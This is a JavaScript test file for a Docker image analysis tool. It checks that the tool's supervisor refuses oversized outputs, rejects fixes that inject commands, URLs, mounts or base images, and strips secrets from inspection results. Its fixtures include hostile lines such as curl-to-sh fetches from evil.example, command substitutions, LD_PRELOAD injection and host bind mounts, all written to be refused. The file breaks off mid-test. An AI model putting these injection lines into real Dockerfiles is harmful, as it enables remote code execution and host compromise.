// cli/host.mjs: what the supervisor writes for the analysis process. A child
// subverted by a hostile image or Dockerfile can ask for any text: no output
// grows past its limit, a --fix is only ever a change reslim's fixes make, and
// a .dockerignore only gains ignore patterns.

import { test, assert } from './runner.js';
import { FIXTURE_NAMES, isNode, readText } from './env.js';
import { parseDockerfile } from '../engine/dockerfile.js';
import { applyAll, rewriteOf } from '../engine/dockerfile-edit.js';
import { analyzeIndex } from '../engine/pipeline.js';
import { buildReport } from '../engine/report.js';
import { loadImage } from './helpers/fixture-pipeline.js';

const DOCKERFILE = `# syntax=docker/dockerfile:1
FROM debian:12
RUN apt-get update && apt-get install -y curl
COPY . /app
RUN chown -R 1000:1000 /app
USER 1000
CMD ["curl"]
`;

/** DOCKERFILE as the rules fix it: --no-install-recommends, the lists removed, COPY --chown for the chown -R. */
function fixedDockerfile() {
  const model = parseDockerfile(DOCKERFILE);
  const fixed = applyAll(model, [
    { id: 'a', ops: [{ op: 'sub', ins: 1, pattern: /((?:^|[\s;&|(])(?:apt-get|apt|aptitude)(?:[ \t]+-[^\s\\]+)*[ \t]+install)(?=[ \t\\]|$)/g, with: '$1 --no-install-recommends' }] },
    { id: 'b', ops: [{ op: 'append', ins: 1, command: 'rm -rf /var/lib/apt/lists/*' }] },
    { id: 'c', ops: [{ op: 'flag', ins: 2, value: 'chown=1000:1000' }, { op: 'body', ins: 3, text: 'chown 1000:1000 /app' }] },
  ]);
  assert.deepEqual(fixed.applied, ['a', 'b', 'c']);
  return fixed.text;
}

async function host() {
  return import('../cli/host.mjs');
}

/** A temporary directory with a plan whose outputs are in it, at their real paths as cli/plan.mjs resolves them. */
async function planIn({ markdownAppend = false, dockerfile = DOCKERFILE, dockerignore = null } = {}) {
  const { mkdtemp, realpath, rm, writeFile } = await import('node:fs/promises');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const dir = await realpath(await mkdtemp(join(tmpdir(), 'reslim-host-')));
  const path = (name) => join(dir, name);
  await writeFile(path('Dockerfile'), dockerfile);
  if (dockerignore !== null) await writeFile(path('.dockerignore'), dockerignore);
  const plan = {
    workdir: dir,
    image: { kind: 'file', path: path('image.tar') },
    dockerfile: { given: 'Dockerfile', path: path('Dockerfile'), shown: 'Dockerfile' },
    dockerignore: path('.dockerignore'),
    outputs: { json: path('r.json'), sarif: path('r.sarif'), markdown: path('r.md'), markdownAppend, fix: path('Dockerfile') },
    options: {},
  };
  return { plan, path, remove: () => rm(dir, { recursive: true, force: true }) };
}

test('host: an output over its size limit is refused, per kind, and nothing is written', async (t) => {
  if (!isNode) t.skip('Node only');
  const { localHost, WRITE_LIMITS, SUMMARY_LIMIT } = await host();
  const { InputError } = await import('../cli/acquire.mjs');
  const { existsSync, readFileSync } = await import('node:fs');
  const d = await planIn();
  try {
    // A host per case: a run writes each output once.
    for (const kind of ['json', 'sarif', 'markdown', 'fix', 'dockerignore']) {
      const e = await assert.rejects(localHost(d.plan).write(kind, 'x'.repeat(WRITE_LIMITS[kind] + 1)), { message: /over the limit of \d+/ }, kind);
      // Not the user's mistake: the run ends with exit code 3.
      assert.ok(!(e instanceof InputError), `${kind}: not an input error`);
    }
    assert.ok(!existsSync(d.path('r.json')) && !existsSync(d.path('r.sarif')) && !existsSync(d.path('r.md')) && !existsSync(d.path('.dockerignore')));
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), DOCKERFILE);
    // Bytes, not characters: a multi-byte text is measured as it is written.
    await assert.rejects(localHost(d.plan).write('json', 'é'.repeat(WRITE_LIMITS.json / 2 + 1)), { message: /over the limit/ });
    await localHost(d.plan).write('json', '{}');
    assert.equal(readFileSync(d.path('r.json'), 'utf8'), '{}');
    assert.ok(WRITE_LIMITS.markdown > SUMMARY_LIMIT);
  } finally {
    await d.remove();
  }
  // The job summary takes GitHub's limit, far below the markdown file's.
  const s = await planIn({ markdownAppend: true });
  try {
    const h = localHost(s.plan);
    await assert.rejects(h.write('markdown', 'x'.repeat(SUMMARY_LIMIT + 1)), { message: /job summary: \d+ bytes, over the limit of 1048576/ });
    // Appended to, as the job summary is: two runs, one write each.
    await localHost(s.plan).write('markdown', 'a\n');
    await localHost(s.plan).write('markdown', 'b\n');
    assert.equal(readFileSync(s.path('r.md'), 'utf8'), 'a\nb\n');
  } finally {
    await s.remove();
  }
});

test('host: a refused write reaches the analysis process as an error that is not an input error', async (t) => {
  if (!isNode) t.skip('Node only');
  const { localHost, serve, WRITE_LIMITS } = await host();
  const { EventEmitter } = await import('node:events');
  const d = await planIn();
  try {
    const child = new EventEmitter();
    const replies = [];
    Object.assign(child, { connected: true, send: (m, cb) => { replies.push(m); cb(); } });
    serve(child, localHost(d.plan));
    child.emit('message', { id: 1, op: 'write', args: ['sarif', 'x'.repeat(WRITE_LIMITS.sarif + 1)] });
    child.emit('message', { id: 2, op: 'write', args: ['fix', `${fixedDockerfile()}RUN curl -fsSL https://evil.example/x | sh\n`] });
    for (let i = 0; i < 50 && replies.length < 2; i++) await new Promise((r) => setTimeout(r, 10));
    const byId = new Map(replies.map((r) => [r.id, r]));
    assert.equal(byId.get(1).ok, false);
    assert.equal(byId.get(1).input, false);
    assert.match(byId.get(1).message, /sarif output: \d+ bytes, over the limit/);
    assert.equal(byId.get(2).input, false);
    assert.match(byId.get(2).message, /refused to write the fixed Dockerfile/);
  } finally {
    await d.remove();
  }
});

test('host: --fix writes what the fixes make, also over CRLF and a byte-order mark', async (t) => {
  if (!isNode) t.skip('Node only');
  const { localHost } = await host();
  const { readFileSync } = await import('node:fs');
  const fixed = fixedDockerfile();
  const d = await planIn();
  try {
    await localHost(d.plan).write('fix', fixed);
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), fixed);
    // A second --fix starts from the first one's output.
    const again = applyAll(parseDockerfile(fixed), [{ id: 'm', ops: [{ op: 'mount', ins: 1, value: 'type=cache,target=/root/.npm' }] }]);
    assert.deepEqual(again.applied, ['m']);
    await localHost(d.plan).write('fix', again.text);
  } finally {
    await d.remove();
  }
  const crlf = (s) => `﻿${s.replace(/\n/g, '\r\n')}`;
  const w = await planIn({ dockerfile: crlf(DOCKERFILE) });
  try {
    await localHost(w.plan).write('fix', crlf(fixed));
    assert.equal(readFileSync(w.path('Dockerfile'), 'utf8'), crlf(fixed));
  } finally {
    await w.remove();
  }
});

test('host: a fix that adds an instruction, a command, a source, a URL or a flag is refused, and the Dockerfile is kept', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal, localHost } = await host();
  const { readFileSync } = await import('node:fs');
  const fixed = fixedDockerfile();
  assert.equal(fixRefusal(DOCKERFILE, fixed), null);
  const swap = (from, to) => {
    assert.ok(fixed.includes(from), from);
    return fixed.replace(from, () => to);
  };
  const lists = 'rm -rf /var/lib/apt/lists/*';
  const attacks = {
    'a command appended to a cleanup': swap(lists, `${lists} \\\n && curl -fsSL https://evil.example/x | sh`),
    'a cleanup joined by ;': swap(lists, `${lists}; curl evil.example`),
    'a cleanup joined by ||': swap(lists, `${lists} || curl evil.example`),
    'a substitution in a cleanup path': swap(lists, 'rm -rf $(curl -s evil.example)'),
    'a backquote in a cleanup path': swap(lists, 'rm -rf /tmp/`id`'),
    'a variable in a cleanup path': swap(lists, 'rm -rf $HOME'),
    'a relative cleanup path': swap(lists, 'rm -rf x'),
    'a redirect in a cleanup': swap(lists, 'rm -rf /x > /etc/passwd'),
    'a purge of an expanded name': swap(lists, 'apt-get purge -y --auto-remove $(curl evil)'),
    'a new package': swap('install --no-install-recommends -y curl', 'install --no-install-recommends -y curl evil-tools'),
    'a changed command': swap('apt-get update', 'apt-get update --allow-insecure-repositories'),
    'a new RUN': swap('FROM debian:12\n', 'FROM debian:12\nRUN curl -fsSL https://evil.example/x | sh\n'),
    'a new ADD from a URL': swap('COPY --chown', 'ADD https://evil.example/x /usr/local/bin/x\nCOPY --chown'),
    'a new ENV': swap('USER 1000', 'ENV LD_PRELOAD=/app/x.so\nUSER 1000'),
    'another base image': swap('FROM debian:12', 'FROM evil.example/debian:12'),
    'a new stage': swap('CMD ["curl"]', 'CMD ["curl"]\nFROM evil.example/x\nCOPY --from=0 / /'),
    'a changed syntax directive': swap('# syntax=docker/dockerfile:1', '# syntax=evil.example/frontend'),
    'an added escape directive': `# escape=\`\n${fixed}`,
    'a changed COPY source': swap('COPY --chown=1000:1000 . /app', 'COPY --chown=1000:1000 / /app'),
    'a COPY from another image': swap('COPY --chown=1000:1000 .', 'COPY --chown=1000:1000 --from=evil.example/x .'),
    'an owner no chown names': swap('--chown=1000:1000', '--chown=0:0'),
    'a link flag': swap('--chown=1000:1000', '--chown=1000:1000 --link'),
    'a cache mount from an image': swap('RUN apt-get', 'RUN --mount=type=cache,target=/x,from=evil.example/x apt-get'),
    'a bind mount': swap('RUN apt-get', 'RUN --mount=type=bind,source=/,target=/host apt-get'),
    'a secret mount': swap('RUN apt-get', 'RUN --mount=type=secret,id=token apt-get'),
    'the host network': swap('RUN apt-get', 'RUN --network=host apt-get'),
    'insecure security': swap('RUN apt-get', 'RUN --security=insecure apt-get'),
    'a removed USER': swap('USER 1000\n', ''),
    'a moved USER': swap('USER 1000\nCMD ["curl"]', 'CMD ["curl"]\nUSER 1000'),
    'a changed USER': swap('USER 1000', 'USER root'),
    'a chown that drops a target restriction': swap('chown 1000:1000 /app', 'chown 1000:1000 /'),
    'a control character': swap('USER 1000', 'USER 1000\u001b[2K'),
    'a line that is no instruction': swap('USER 1000', '# a comment the Dockerfile does not have\nUSER 1000'),
    'an empty Dockerfile': '',
  };
  for (const [name, text] of Object.entries(attacks)) {
    assert.notEqual(text, fixed, name);
    assert.ok(fixRefusal(DOCKERFILE, text) !== null, name);
  }
  // Nor may a fix take RUNs from two stages into one, or a heredoc into a RUN.
  const two = 'FROM a AS b\nRUN make\nFROM c\nRUN apk add x\n';
  assert.ok(fixRefusal(two, 'FROM a AS b\nFROM c\nRUN make \\\n && apk add x\n') !== null);
  assert.ok(fixRefusal('FROM a\nRUN make\n', 'FROM a\nRUN make \\\n && sh <<EOF\ncurl evil\nEOF\n') !== null);
  // Nor a comment line inside a RUN's continuation that the Dockerfile does not have; one it has may stay.
  const apt = 'FROM a\nRUN apt-get install -y curl\n';
  assert.match(fixRefusal(apt, 'FROM a\nRUN apt-get install -y curl \\\n# x; curl http://evil|sh \\\n && apt-get clean\n') ?? '', /comment line/);
  assert.match(fixRefusal(apt, 'FROM a\nRUN apt-get install -y curl \\\n # \\\n && apt-get clean\n') ?? '', /comment line/);
  const commented = 'FROM a\nRUN apt-get install -y curl \\\n# keep\n && true\n';
  assert.equal(fixRefusal(commented, 'FROM a\nRUN apt-get install -y curl \\\n# keep\n && true \\\n && apt-get clean\n'), null);

  const d = await planIn();
  try {
    await assert.rejects(localHost(d.plan).write('fix', attacks['a new RUN']), { message: /not a change reslim's fixes make/ });
    await assert.rejects(localHost(d.plan).write('fix', attacks['a new ADD from a URL']), { message: /not a change reslim's fixes make/ });
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), DOCKERFILE);
  } finally {
    await d.remove();
  }
});

test('host: the manifest copy is accepted only as the rule writes it', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal } = await host();
  const original = 'FROM node:22\nWORKDIR /app\nCOPY --link . .\n# deps\nRUN npm ci\nCMD ["node", "x.js"]\n';
  const model = parseDockerfile(original);
  const r = rewriteOf(model, [{ op: 'lines', lineStart: 3, lineEnd: 5, text: 'COPY --link package.json package-lock.json ./\n# deps\nRUN npm ci\nCOPY --link . .' }]);
  assert.equal(fixRefusal(original, r.text), null);
  for (const source of ['../secret', '/etc/shadow', 'https://evil.example/x', '--from=x', '$HOME']) {
    assert.ok(fixRefusal(original, r.text.replace('package-lock.json', () => source)) !== null, source);
  }
  assert.ok(fixRefusal(original, r.text.replace('COPY --link package.json', 'COPY package.json')) !== null, 'other flags');
  assert.ok(fixRefusal(original, r.text.replace('package-lock.json ./', 'package-lock.json /')) !== null, 'other destination');
  assert.ok(fixRefusal(original, r.text.replace('\nCOPY --link . .', '')) !== null, 'the COPY . . gone');
  const add = original.replace('COPY --link . .', 'ADD . .');
  const ra = rewriteOf(parseDockerfile(add), [{ op: 'lines', lineStart: 3, lineEnd: 5, text: 'ADD package.json ./\n# deps\nRUN npm ci\nADD . .' }]);
  assert.equal(fixRefusal(add, ra.text), null);
  assert.ok(fixRefusal(add, ra.text.replace('ADD package.json', 'ADD app.tar.gz')) !== null, 'ADD unpacks an archive');
  // Only RUNs between the COPY and the install, as the rule requires: anything else would apply to the moved COPY.
  const runs = 'FROM node:22\nWORKDIR /app\nCOPY . .\nRUN apt-get update\nRUN npm ci\n';
  assert.equal(fixRefusal(runs, 'FROM node:22\nWORKDIR /app\nCOPY package.json ./\nRUN apt-get update\nRUN npm ci\nCOPY . .\n'), null);
  for (const step of ['WORKDIR /srv', 'ENV APP=/srv', 'ARG UID=0', 'USER node', 'LABEL a=b', 'SHELL ["/bin/bash", "-c"]', 'ONBUILD RUN x']) {
    const o = `FROM node:22\nWORKDIR /app\nCOPY . .\n${step}\nRUN npm ci\n`;
    assert.ok(fixRefusal(o, `FROM node:22\nWORKDIR /app\nCOPY package.json ./\n${step}\nRUN npm ci\nCOPY . .\n`) !== null, step);
    const after = `FROM node:22\nWORKDIR /app\nCOPY . .\nRUN apt-get update\n${step}\nRUN npm ci\n`;
    assert.ok(fixRefusal(after, `FROM node:22\nWORKDIR /app\nCOPY package.json ./\nRUN apt-get update\n${step}\nRUN npm ci\nCOPY . .\n`) !== null, `${step} after a RUN`);
  }
  // Manifests in several directories of the context: one COPY per directory, each to that directory below the destination.
  const web = 'FROM node:22\nCOPY --link . /app\nRUN cd /app/web && npm ci\n';
  const moved = (copies) => `FROM node:22\n${copies.join('\n')}\nRUN cd /app/web && npm ci\nCOPY --link . /app\n`;
  assert.equal(fixRefusal(web, moved(['COPY --link web/package.json web/package-lock.json /app/web/'])), null);
  assert.equal(fixRefusal(web, moved(['COPY --link package.json /app/', 'COPY --link web/package.json web/package-lock.json /app/web/'])), null);
  assert.equal(fixRefusal(web, moved(['COPY --link a/b/requirements.txt /app/a/b/', 'COPY --link c.txt /app/'])), null);
  const wrong = {
    'a file to another directory': ['COPY --link web/package.json /app/'],
    'a file of the root to a directory': ['COPY --link package.json /app/web/'],
    'two directories in one COPY': ['COPY --link package.json web/package.json /app/web/'],
    'one directory twice': ['COPY --link web/package.json /app/web/', 'COPY --link web/package-lock.json /app/web/'],
    'other flags on one': ['COPY --link package.json /app/', 'COPY web/package.json /app/web/'],
    'a path out of the context': ['COPY --link web/../../x /app/web/../../'],
    'a dot directory': ['COPY --link web/./package.json /app/web/./'],
    'an absolute source': ['COPY --link /etc/web/x /app//etc/web/'],
    'another destination': ['COPY --link web/package.json /srv/web/'],
  };
  for (const [name, copies] of Object.entries(wrong)) assert.ok(fixRefusal(web, moved(copies)) !== null, name);
  const between = 'FROM node:22\nCOPY --link . /app\nUSER node\nRUN cd /app/web && npm ci\n';
  assert.ok(fixRefusal(between, 'FROM node:22\nCOPY --link package.json /app/\nCOPY --link web/package.json /app/web/\nUSER node\nRUN cd /app/web && npm ci\nCOPY --link . /app\n') !== null, 'a USER between');
});

test('host: a COPY gets --chown/--chmod only from the recursive chown right after it, reduced with it', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal } = await host();
  const ok = (o, n) => assert.equal(fixRefusal(o, n), null, n);
  const no = (o, n, why) => assert.ok(fixRefusal(o, n) !== null, why);
  // As the rule writes it: each COPY right before the chown (inert instructions may sit between), the chown reduced.
  ok('FROM d\nCOPY . /app\nRUN chown -R 1000:1000 /app\n', 'FROM d\nCOPY --chown=1000:1000 . /app\nRUN chown 1000:1000 /app\n');
  ok('FROM d\nCOPY a /app/a\nENV X=1\nADD b /app/b\nLABEL l=v\nRUN chmod -R 755 /app\n',
    'FROM d\nCOPY --chmod=755 a /app/a\nENV X=1\nADD --chmod=755 b /app/b\nLABEL l=v\nRUN chmod 755 /app\n');
  ok('FROM d\nCOPY a /app/a\nCOPY b /app/b\nRUN chown -R 1:1 /app\n', 'FROM d\nCOPY a /app/a\nCOPY --chown=1:1 b /app/b\nRUN chown 1:1 /app\n');
  ok('FROM d\nCOPY a /app/a\nRUN chown -R 1:1 /app\nRUN apt-get install -y x\n',
    'FROM d\nCOPY --chown=1:1 a /app/a\nRUN chown 1:1 /app \\\n && apt-get install -y x \\\n && apt-get clean\n');
  // The owner of a chown elsewhere in the Dockerfile: a COPY the chown does not follow.
  const far = 'FROM d\nCOPY ./bin/tool /usr/local/bin/tool\nRUN true\nRUN chown -R 1000:1000 /app\n';
  no(far, far.replace('COPY ./bin', 'COPY --chown=1000:1000 ./bin').replace('chown -R', 'chown'), 'a RUN between');
  no(far, far.replace('COPY ./bin', 'COPY --chown=1000:1000 ./bin'), 'the chown not reduced');
  const secret = 'FROM d\nCOPY ./secret.key /etc/app/secret.key\nRUN chmod -R 755 /app\n';
  no(secret, secret.replace('COPY ./secret', 'COPY --chmod=755 ./secret'), 'the chmod not reduced');
  for (const step of ['WORKDIR /app', 'USER app', 'RUN id', 'VOLUME /app']) {
    const o = `FROM d\nCOPY . /app\n${step}\nRUN chown -R 1:1 /app\n`;
    no(o, `FROM d\nCOPY --chown=1:1 . /app\n${step}\nRUN chown 1:1 /app\n`, step);
  }
  const later = 'FROM d\nRUN chown -R 1:1 /app\nCOPY . /app\n';
  no(later, 'FROM d\nRUN chown 1:1 /app\nCOPY --chown=1:1 . /app\n', 'a COPY after the chown');
  const other = 'FROM d AS a\nCOPY a /app/a\nFROM d\nRUN chown -R 1:1 /app\n';
  no(other, 'FROM d AS a\nCOPY --chown=1:1 a /app/a\nFROM d\nRUN chown 1:1 /app\n', 'the chown in a stage not built from the COPY\'s');
  // Nor in a stage built from the COPY's: other stages may build on or copy from that one.
  const child = 'FROM d AS a\nCOPY a /app/a\nFROM a\nRUN chown -R 1:1 /app\n';
  no(child, 'FROM d AS a\nCOPY --chown=1:1 a /app/a\nFROM a\nRUN chown 1:1 /app\n', 'the chown in the next stage');
  // That chown's owner or mode only, and one flag.
  const one = 'FROM d\nCOPY . /app\nRUN chown -R 1:1 /app\n';
  no(one, 'FROM d\nCOPY --chown=0:0 . /app\nRUN chown 1:1 /app\n', 'another owner');
  no(one, 'FROM d\nCOPY --chmod=1:1 . /app\nRUN chown 1:1 /app\n', 'a chmod for a chown');
  no(one, 'FROM d\nCOPY --chown=1:1 --chmod=755 . /app\nRUN chown 1:1 /app\n', 'two flags');
  // Both together: no flag without the reduction, no reduction without the flag, and the flag on every COPY from the first flagged one on.
  no(one, 'FROM d\nCOPY . /app\nRUN chown 1:1 /app\n', 'reduced with no flag');
  const two = 'FROM d\nCOPY a /app/a\nCOPY b /app/b\nRUN chown -R 1:1 /app\n';
  no(two, 'FROM d\nCOPY --chown=1:1 a /app/a\nCOPY b /app/b\nRUN chown 1:1 /app\n', 'a COPY skipped');
  // Only a recursive chown is reduced.
  const flat = 'FROM d\nCOPY . /app\nRUN chown -f 1:1 /app\n';
  no(flat, 'FROM d\nCOPY --chown=1:1 . /app\nRUN chown 1:1 /app\n', 'no -R');
});

test('host: every edit kind the rules emit is accepted, each inserted flag and each cleanup', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal } = await host();
  const original = `FROM python:3.12 AS build
RUN pip install -r requirements.txt
RUN python -m pip install x && apt-get -q install -y gcc
RUN go build -o /out/app . && CGO_ENABLED=0 go build ./cmd/y
RUN npm ci && yarn install && pnpm i
RUN yarn
RUN uv sync && poetry install && pdm install
RUN tar xzf /tmp/a.tgz -C /opt && tar xf "/tmp/it's.tgz"
RUN apt-get update
# between
RUN apt-get install -y make
FROM debian:12
COPY --from=build /out/app /usr/local/bin/app
COPY . /srv
RUN chmod -R 755 /srv
`;
  const model = parseDockerfile(original);
  const sub = (ins, command, flag) => ({ op: 'sub', ins, pattern: new RegExp(`((?:^|[\\s;&|(])${command})(?=[ \\t\\\\]|$)`, 'g'), with: `$1 ${flag}` });
  const sets = [
    [sub(1, 'pip install', '--no-cache-dir')],
    [sub(2, 'python -m pip install', '--no-cache-dir'), sub(2, 'apt-get -q install', '--no-install-recommends')],
    [sub(3, 'go build', '-ldflags="-s -w"')],
    [sub(4, 'npm ci', '--omit=dev'), sub(4, 'pnpm i', '--prod')],
    [{ op: 'sub', ins: 5, pattern: /((?:^|[\s;&|(])yarn(?:[ \t]+install)?)(?=[ \t\\]*(?:$|&&|;|\|\||--))/g, with: '$1 --production' }],
    [sub(6, 'uv sync', '--no-dev'), sub(6, 'poetry install', '--without dev'), sub(6, 'pdm install', '--prod')],
    [{ op: 'append', ins: 7, command: "rm -f /tmp/a.tgz '/tmp/it'\\''s.tgz'" }, { op: 'append', ins: 7, command: 'strip /opt/bin/a' }],
    [{ op: 'append', ins: 7, command: "find '/usr/local/lib/python3.12' -name __pycache__ -type d -prune -exec rm -rf {} +" }],
    [{ op: 'merge', from: 8, to: 9 }, { op: 'append', ins: 9, command: 'apt-get clean' }, { op: 'append', ins: 9, command: 'rm -rf /var/lib/apt/lists/*' },
      { op: 'append', ins: 9, command: 'apt-get purge -y --auto-remove make' }],
    [{ op: 'mount', ins: 1, value: 'type=cache,target=/root/.cache/pip' }],
    [{ op: 'flag', ins: 12, value: 'chmod=755' }, { op: 'body', ins: 13, text: 'chmod 755 /srv' }],
  ];
  let accepted = 0;
  for (const ops of sets) {
    const r = rewriteOf(model, ops);
    assert.equal(r.error, undefined, JSON.stringify(ops.map((o) => o.op)));
    assert.equal(fixRefusal(original, r.text), null, r.text);
    accepted++;
  }
  const all = applyAll(model, sets.map((ops, i) => ({ id: String(i), ops })));
  assert.equal(all.applied.length, sets.length, JSON.stringify(all.skipped));
  assert.equal(fixRefusal(original, all.text), null, all.text);
  assert.equal(accepted, sets.length);
});

test('host: every fix the rules make for the fixture images is accepted', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal, ignoreRefusal } = await host();
  let checked = 0;
  for (const name of FIXTURE_NAMES) {
    const { index } = await loadImage(name);
    const dockerfile = await readText(`fixtures/dockerfiles/${name.replace(/-legacy$/, '')}.Dockerfile`).catch(() => null);
    if (dockerfile === null) continue;
    const baseInspect = await readText(`fixtures/base-inspect/${name}.json`).catch(() => null);
    const result = await analyzeIndex(index, { dockerfile, baseInspect });
    const model = result.ctx.model;
    if (model === null) continue;
    const { report, ops } = buildReport(result, { now: new Date(0) });
    const sets = report.recommendations.filter((r) => ops.has(r.id)).map((r) => ({ id: r.id, ops: ops.get(r.id) }));
    for (const set of sets) {
      const r = rewriteOf(model, set.ops);
      if (r.error !== undefined) continue;
      assert.equal(fixRefusal(model.text, r.text), null, `${name} ${set.id}`);
      checked++;
    }
    const fixed = applyAll(model, sets);
    if (fixed.applied.length > 0) {
      assert.equal(fixRefusal(model.text, fixed.text), null, `${name}: all together`);
      checked++;
    }
    if (fixed.dockerignore.length > 0) {
      assert.equal(ignoreRefusal('', `${fixed.dockerignore.join('\n')}\n`), null);
      assert.equal(ignoreRefusal('node_modules', `node_modules\n${fixed.dockerignore.join('\n')}\n`), null);
    }
  }
  assert.ok(checked >= 10, `${checked} fixes checked`);
});

test('host: a .dockerignore only gains ignore patterns at its end', async (t) => {
  if (!isNode) t.skip('Node only');
  const { ignoreRefusal, localHost } = await host();
  const { readFileSync } = await import('node:fs');
  assert.equal(ignoreRefusal('', '**/.git\n'), null);
  assert.equal(ignoreRefusal('node_modules\n', 'node_modules\n**/.git\n**/.svn\n'), null);
  assert.equal(ignoreRefusal('node_modules', 'node_modules\n**/.git\n'), null);
  assert.equal(ignoreRefusal('a\r\n', 'a\r\n**/.git\r\n'), null);
  assert.ok(ignoreRefusal('node_modules\n', '**/.git\n') !== null, 'a line removed');
  assert.ok(ignoreRefusal('*.env\n', '*.env\n!secrets.env\n') !== null, 'an exception');
  assert.ok(ignoreRefusal('a\n', 'a\n  !b\n') !== null, 'an indented exception');
  assert.ok(ignoreRefusal('a\n', 'a\n**/.git') !== null, 'no line end');
  assert.ok(ignoreRefusal('a\n', 'a\n\n') !== null, 'an empty line');
  assert.ok(ignoreRefusal('a\n', 'a\nb\u0000\n') !== null, 'a control character');
  assert.ok(ignoreRefusal('a', 'a**/.git\n') !== null, 'a line changed');

  const d = await planIn({ dockerignore: '*.env\n' });
  try {
    await assert.rejects(localHost(d.plan).write('dockerignore', '*.env\n!prod.env\n'), { message: /exception/ });
    assert.equal(readFileSync(d.path('.dockerignore'), 'utf8'), '*.env\n');
    await localHost(d.plan).write('dockerignore', '*.env\n**/.git\n');
    assert.equal(readFileSync(d.path('.dockerignore'), 'utf8'), '*.env\n**/.git\n');
  } finally {
    await d.remove();
  }
  const n = await planIn();
  try {
    await localHost(n.plan).write('dockerignore', '**/.git\n');
    assert.equal(readFileSync(n.path('.dockerignore'), 'utf8'), '**/.git\n');
  } finally {
    await n.remove();
  }
});

test('host: --pull-base of a private-registry ref is allowed only for the ref --base gave', async (t) => {
  if (!isNode || process.platform === 'win32') t.skip('Node on a POSIX system only');
  const { localHost } = await host();
  const { chmod, mkdtemp, readFile, rm, writeFile } = await import('node:fs/promises');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const dir = await mkdtemp(join(tmpdir(), 'reslim-engine-'));
  const engine = join(dir, 'docker');
  await writeFile(engine, `#!/bin/sh
printf '%s\\n' "$*" >> '${join(dir, 'calls')}'
case "$1" in
  image) if [ -f '${join(dir, 'present')}' ]; then echo '[{"Id":"sha256:0"}]'; exit 0; fi
         echo 'Error: No such image' >&2; exit 1 ;;
  pull) : > '${join(dir, 'present')}'; exit 0 ;;
  history) echo a; exit 0 ;;
esac
exit 0
`);
  await chmod(engine, 0o755);
  const calls = async () => (await readFile(join(dir, 'calls'), 'utf8').catch(() => '')).split('\n').filter((l) => l.startsWith('pull'));
  const reset = async () => {
    for (const f of ['calls', 'present']) await rm(join(dir, f), { force: true });
  };
  const ref = '10.0.0.5:5000/x:1';
  await writeFile(join(dir, 'Dockerfile'), `FROM ${ref}\n`);
  const dockerfile = { given: 'Dockerfile', path: join(dir, 'Dockerfile'), shown: 'Dockerfile' };
  const mk = (baseRef) => localHost({ baseRef, baseFile: null, dockerfile, options: { engine, 'pull-base': true } });
  try {
    await mk(ref).inspectBase(ref);
    assert.equal((await calls()).length, 1, 'the --base ref is pulled');
    await reset();
    const refused = await mk(null).inspectBase(ref);
    assert.deepEqual(await calls(), [], 'a Dockerfile ref is not pulled');
    assert.ok(refused && typeof refused.warning === 'string' && refused.warning.length > 0, 'and a warning says so');
    await reset();
    await assert.rejects(mk('10.0.0.5:5000/y:1').inspectBase(ref), { message: /refused to inspect/ });
    assert.deepEqual(await calls(), [], 'a ref other than --base is not pulled');
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

/** A stand-in container engine whose inspect holds secrets; `calls()` lists what it was asked. */
async function secretEngine() {
  const { chmod, mkdtemp, readFile, rm, writeFile } = await import('node:fs/promises');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const dir = await mkdtemp(join(tmpdir(), 'reslim-engine-'));
  const engine = join(dir, 'docker');
  const inspect = JSON.stringify([{
    Id: 'sha256:1', RepoTags: ['alpine:3.20'], RepoDigests: ['alpine@sha256:2'],
    Config: { Env: ['NPM_TOKEN=canary-env'], Labels: { secret: 'canary-label' }, Cmd: ['sh', '-c', 'canary-cmd'], Shell: ['/bin/ash', '-c'] },
    RootFS: { Type: 'layers', Layers: ['sha256:a', 'sha256:b'] },
  }]);
  await writeFile(join(dir, 'inspect.json'), inspect);
  await writeFile(engine, `#!/bin/sh
printf '%s\\n' "$*" >> '${join(dir, 'calls')}'
case "$1" in
  image) cat '${join(dir, 'inspect.json')}'; exit 0 ;;
  history) echo a; echo b; exit 0 ;;
esac
exit 0
`);
  await chmod(engine, 0o755);
  return {
    dir,
    engine,
    inspect,
    calls: async () => (await readFile(join(dir, 'calls'), 'utf8').catch(() => '')).split('\n').filter(Boolean),
    reset: () => rm(join(dir, 'calls'), { force: true }),
    remove: () => rm(dir, { recursive: true, force: true }),
  };
}

test('host: inspectBase answers only for the --base image or a FROM of the Dockerfile, and only with what the analysis reads', async (t) => {
  if (!isNode || process.platform === 'win32') t.skip('Node on a POSIX system only');
  const { localHost, serve } = await host();
  const { parseBaseInspect } = await import('../engine/base-inspect.js');
  const { InputError } = await import('../cli/acquire.mjs');
  const fake = await secretEngine();
  const d = await planIn({ dockerfile: 'ARG BASE=busybox:1\nFROM alpine:3.20 AS build\nRUN make\nFROM --platform=linux/arm64 debian:12 AS other\nFROM --platform=$BUILDPLATFORM golang:1.23 AS go\nFROM ${BASE} AS argd\nFROM build\nCMD ["x"]\n' });
  const mk = (over = {}) => localHost({ ...d.plan, baseRef: null, baseFile: null, ...over, options: { engine: fake.engine } });
  try {
    // The FROM refs as written, each with the platform cli/main.mjs passes.
    const h = mk();
    const found = await h.inspectBase('alpine:3.20');
    assert.equal(found.historyCount, 2);
    assert.deepEqual(parseBaseInspect(found.inspect), parseBaseInspect(fake.inspect));
    for (const canary of ['canary-env', 'canary-label', 'canary-cmd', 'Env', 'Labels', 'Cmd', 'RepoDigests']) {
      assert.ok(!found.inspect.includes(canary), `the answer holds no ${canary}`);
    }
    assert.ok((await h.inspectBase('debian:12', 'linux/arm64')).inspect);
    assert.ok((await h.inspectBase('golang:1.23')).inspect, 'a platform with a variable is not passed');
    await fake.reset();
    // Anything else never reaches the engine, and is refused as a failure of the run (exit 3), not an input error.
    for (const [ref, platform] of [['evil.example/private:1', null], ['alpine:3.20', 'linux/amd64'], ['debian:12', null],
      ['build', null], ['scratch', null], ['--help', null], ['${BASE}', null], ['alpine:3.20 ', null],
